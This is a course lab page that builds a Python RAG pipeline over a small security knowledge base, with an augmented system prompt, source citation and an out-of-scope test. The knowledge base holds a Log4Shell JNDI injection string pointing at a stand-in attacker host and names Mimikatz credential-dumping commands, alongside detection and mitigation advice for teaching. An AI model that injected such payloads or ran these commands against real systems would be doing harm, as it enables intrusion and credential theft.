# Lab — Exercise 3: The Full RAG Pipeline

> **How to use this page:** Read the [lecture](lecture.md) first. Then follow each step in order and write the code into your script file as you go. By the final step you have a complete, runnable Python script.

---

## Step 1: Create your script file

Create a new file called `03_rag_pipeline.py` in this folder.

> Requires: `pip install sentence-transformers`
> Requires one API key (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY` or `GOOGLE_API_KEY`), or a local Ollama model named in `OLLAMA_MODEL`. The [lesson 4.3 index](../../03_llm_api/README.md) lists the package and the setting for each.
> Without one, Steps 2 to 4 still work. The **Run** button of the training site never passes a key on, so start your file in your own terminal.

---

## Step 2: Add the imports and set up both models

This exercise combines the embedding model (for retrieval) with the LLM client (for generation). The `sys.path` line lets Python find `llm_client.py`, which is two folders up, in `stage4_genai`.

```python
import numpy as np
from sklearn.metrics.pairwise import cosine_similarity
from sentence_transformers import SentenceTransformer
import sys, os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', '..'))
from llm_client import get_client

embed_model = SentenceTransformer("all-MiniLM-L6-v2")

provider, llm_client = get_client()
if llm_client is None:
    print("No provider set. Set ANTHROPIC_API_KEY, OPENAI_API_KEY, GOOGLE_API_KEY or OLLAMA_MODEL.")
    print("(Task 1 — building the augmented prompt — still works without an API key.)")

print(f"Embedding model: all-MiniLM-L6-v2")
if llm_client:
    print(f"LLM provider: {provider}")
```

---

## Step 3: Add the knowledge base and index-building helpers

The `build_index` and `retrieve` functions are the same retrieval logic as in Exercise 2, with the same 60-word chunks and 15 words of overlap, reproduced here so this file runs standalone. `QUESTIONS` are the three security questions you will answer using the RAG pipeline.

Add this to your file:

```python
KNOWLEDGE_BASE = {
    "mimikatz": """
Mimikatz extracts plaintext passwords and NTLM hashes from Windows LSASS memory.
Common techniques: sekurlsa::logonpasswords, lsadump::dcsync, kerberos::golden for Golden Ticket attacks.
Detection: monitor LSASS memory access by non-system processes using Sysmon Event ID 10.
Unexpected access to lsass.exe from procdump, taskmgr, or unsigned binaries triggers high alerts.
Mitigations: Credential Guard, disable WDigest, Protected Users group, LSA Protection.
""",
    "log4shell": """
CVE-2021-44228 Log4Shell is a critical RCE in Apache Log4j2 versions 2.0-beta9 through 2.14.1.
Attack vector: inject ${jndi:ldap://attacker.com/x} into any logged field.
No authentication required; CVSS score 10.0.
Remediation: upgrade to Log4j 2.17.1 or later. Detection: outbound LDAP, jndi patterns in web logs.
""",
    "ransomware": """
Ransomware incident response phases:
Phase 1 (0-30 min): confirm indicators, find Patient Zero, do NOT reboot.
Phase 2: isolate via VLAN, disable accounts, block C2.
Phase 3: remove persistence, reset credentials, patch initial access vector.
Phase 4: restore from clean backups, monitor for re-infection.
""",
    "lateral_movement": """
Lateral movement detection: SMB anomalies (Event 4624 type 3), unusual RDP, PsExec/WMI execution.
Pass-the-Hash reuses NTLM hashes. Baseline admin behaviour to detect anomalies.
Alert when admin tools appear on non-admin workstations.
""",
    "phishing": """
Identify phishing by checking SPF/DKIM/DMARC, sender domain age, and URL redirect chains.
Hash attachments and check VirusTotal. Sandbox unknown executables.
Spear-phishing uses OSINT; BEC uses lookalike domains and urgency.
""",
    "network_segmentation": """
Segment: DMZ for internet-facing services, separate VLAN for OT/ICS, isolated network for DCs.
Zero-trust: verify every request, assume breach. Microsegmentation limits east-west traffic.
Document all segment boundaries and authorised communication paths.
""",
}

QUESTIONS = [
    "What Sysmon event ID should I monitor for credential dumping attacks?",
    "What are the first steps when ransomware is detected in my environment?",
    "How can I prevent lateral movement between network segments?",
]

def build_index(kb):
    all_chunks = []
    for doc_id, text in kb.items():
        words = text.split()
        step = 45  # 60-word chunks with 15 words of overlap, as in exercise 2
        for i in range(0, len(words), step):
            chunk = " ".join(words[i:i + 60])
            if len(chunk.split()) >= 10:
                all_chunks.append((doc_id, chunk))
    texts = [c[1] for c in all_chunks]
    idx = embed_model.encode(texts)
    return all_chunks, idx

def retrieve(query, all_chunks, index, top_k=3):
    q = embed_model.encode([query])
    sims = cosine_similarity(q, index)[0]
    top = np.argsort(sims)[::-1][:top_k]
    return [(float(sims[i]), all_chunks[i][0], all_chunks[i][1]) for i in top]

all_chunks, index = build_index(KNOWLEDGE_BASE)
print(f"Index built: {len(all_chunks)} chunks from {len(KNOWLEDGE_BASE)} documents\n")
```

Run your file. With a Claude key you should see:

```text
Provider: Claude (Anthropic)
Embedding model: all-MiniLM-L6-v2
LLM provider: claude
Index built: 7 chunks from 6 documents
```

`llm_client.py` prints the first line. With another provider, the two provider lines differ. Without a key you see the list of settings it accepts.

Seven chunks from six documents: every document fits in one chunk. Only the Mimikatz text, with 56 words, is long enough for a second one, which repeats its last 11 words.

---

## Step 4: Build the augmented system prompt

`build_rag_prompt` retrieves the top-k chunks and formats them as a `CONTEXT` block inside the system prompt. The instruction "using ONLY the information in the context below" lowers the risk of an invented answer. It is an instruction, not a guarantee, so the prompt also asks for the source.

```python
def build_rag_prompt(query, top_k=3):
    results = retrieve(query, all_chunks, index, top_k=top_k)
    context = "\n\n".join(
        [f"[Source: {doc_id}]\n{chunk}" for score, doc_id, chunk in results]
    )
    return (
        "You are a security analyst assistant.\n"
        "Answer the user's question using ONLY the information in the context below.\n"
        "If the answer is not in the context, say 'I don't have that information in my knowledge base.'\n"
        "Always cite which [Source: ...] you used.\n"
        "Keep the answer under 150 words.\n\n"
        f"CONTEXT:\n{context}"
    )

print("\n=== Augmented prompt for question 1 ===")
print(build_rag_prompt(QUESTIONS[0]))
```

Run your file. You should see the full system prompt:

```text
=== Augmented prompt for question 1 ===
You are a security analyst assistant.
Answer the user's question using ONLY the information in the context below.
If the answer is not in the context, say 'I don't have that information in my knowledge base.'
Always cite which [Source: ...] you used.
Keep the answer under 150 words.

CONTEXT:
[Source: lateral_movement]
Lateral movement detection: SMB anomalies (Event 4624 type 3), unusual RDP, PsExec/WMI execution. Pass-the-Hash reuses NTLM hashes. Baseline admin behaviour to detect anomalies. Alert when admin tools appear on non-admin workstations.

[Source: mimikatz]
alerts. Mitigations: Credential Guard, disable WDigest, Protected Users group, LSA Protection.

[Source: mimikatz]
Mimikatz extracts plaintext passwords and NTLM hashes from Windows LSASS memory. Common techniques: sekurlsa::logonpasswords, lsadump::dcsync, kerberos::golden for Golden Ticket attacks. Detection: monitor LSASS memory access by non-system processes using Sysmon Event ID 10. Unexpected access to lsass.exe from procdump, taskmgr, or unsigned binaries triggers high alerts. Mitigations: Credential Guard, disable WDigest, Protected Users group, LSA Protection.
```

The best match is `lateral_movement`, not `mimikatz`. The chunk that holds the answer, Sysmon Event ID 10, comes third. With only the best chunk, the model could not answer this question from the context. That is why the pipeline sends three.

---

## Step 5: Full RAG call — compare pure LLM vs RAG

Send the same question twice, first without and then with the retrieved context. Sysmon Event ID 10 is in the knowledge base, so the RAG answer should name it and cite its source. The first answer comes from the model's training. It may be right too, but it cannot cite your documents.

```python
if llm_client:
    print("\n=== Pure LLM (no context) ===")
    pure_resp = llm_client.chat(
        system="You are a security analyst assistant. Keep the answer under 150 words.",
        messages=[{"role": "user", "content": QUESTIONS[0]}],
        max_tokens=600,
    )
    print(pure_resp)

    print("\n=== RAG answer (with retrieved context) ===")
    rag_system = build_rag_prompt(QUESTIONS[0])
    rag_resp = llm_client.chat(
        system=rag_system,
        messages=[{"role": "user", "content": QUESTIONS[0]}],
        max_tokens=600,
    )
    print(rag_resp)
else:
    print("(Skipping Task 2 — no API key found)")
```

Run your file. You should see two answers. The wording differs on every run:

```text
=== Pure LLM (no context) ===
<the model's answer>

=== RAG answer (with retrieved context) ===
<the model's answer>
```

Check the second answer: does it name Sysmon Event ID 10, and does it cite `[Source: mimikatz]`? The prompt asks for less than 150 words, and `max_tokens=600` leaves enough room for them, so the answer should not stop in the middle of a sentence.

---

## Step 6: Three-question Q&A session

Running all three questions through the full pipeline shows the range of the knowledge base. For each question the retrieved sources tell you which documents the answer is grounded in.

```python
if llm_client:
    print("\n=== 3-Question Q&A Session ===\n")
    for question in QUESTIONS:
        results = retrieve(question, all_chunks, index, top_k=3)
        sources = ", ".join(f"{doc_id} ({score:.2f})" for score, doc_id, _ in results)
        rag_system = build_rag_prompt(question, top_k=3)
        answer = llm_client.chat(
            system=rag_system,
            messages=[{"role": "user", "content": question}],
            max_tokens=600,
        )
        print(f"Q: {question}")
        print(f"Retrieved: {sources}")
        print(f"A: {answer}\n")
else:
    print("(Skipping Task 3 — no API key found)")
```

Run your file. The `Retrieved` lines are the same on every run, only the answers differ:

```text
=== 3-Question Q&A Session ===

Q: What Sysmon event ID should I monitor for credential dumping attacks?
Retrieved: lateral_movement (0.48), mimikatz (0.45), mimikatz (0.43)
A: <the model's answer>

Q: What are the first steps when ransomware is detected in my environment?
Retrieved: ransomware (0.66), phishing (0.27), mimikatz (0.23)
A: <the model's answer>

Q: How can I prevent lateral movement between network segments?
Retrieved: network_segmentation (0.28), lateral_movement (0.26), mimikatz (0.04)
A: <the model's answer>
```

Look at the third question. Its last chunk scores 0.04 and is not about network segments. Top-k returns three chunks even when only two fit.

---

## Step 7: Out-of-scope question (bonus)

When the knowledge base does not contain the answer, the RAG system should say so instead of inventing one. This tests whether the "ONLY the information in the context" instruction works.

```python
if llm_client:
    OUT_OF_SCOPE = "What is the best antivirus software to buy?"
    print("\n=== Out-of-scope question ===")
    results = retrieve(OUT_OF_SCOPE, all_chunks, index, top_k=3)
    print(f"Query: {OUT_OF_SCOPE}")
    print("Retrieved chunks (low relevance expected):")
    for score, doc_id, chunk in results:
        print(f"  {score:.4f} | {doc_id} | {chunk[:60]}...")
    rag_system = build_rag_prompt(OUT_OF_SCOPE, top_k=3)
    answer = llm_client.chat(
        system=rag_system,
        messages=[{"role": "user", "content": OUT_OF_SCOPE}],
        max_tokens=600,
    )
    print(f"\nRAG answer: {answer}")

print("\n--- Exercise 3 complete. RAG workshop finished! ---")
print("--- Open solution_rag_pipeline.py to compare your implementation. ---")
```

Run your file. You should see:

```text
=== Out-of-scope question ===
Query: What is the best antivirus software to buy?
Retrieved chunks (low relevance expected):
  0.2551 | mimikatz | alerts. Mitigations: Credential Guard, disable WDigest, Prot...
  0.2319 | ransomware | Ransomware incident response phases: Phase 1 (0-30 min): con...
  0.2084 | mimikatz | Mimikatz extracts plaintext passwords and NTLM hashes from W...

RAG answer: <the model's answer>
```

The RAG answer should say that it does not have that information, rather than recommend a product.

The scores alone are a weak signal here. The best off-topic chunk scores 0.26, almost as much as the best chunk for the third question in Step 6 (0.28). So the instruction in the prompt has to catch this case.

---

## Your completed script

At this point your file contains all the working code. If anything looks different, compare it with [solution_rag_pipeline.py](solution_rag_pipeline.py).

**Next step**

- Back to the [lesson index](../README.md)
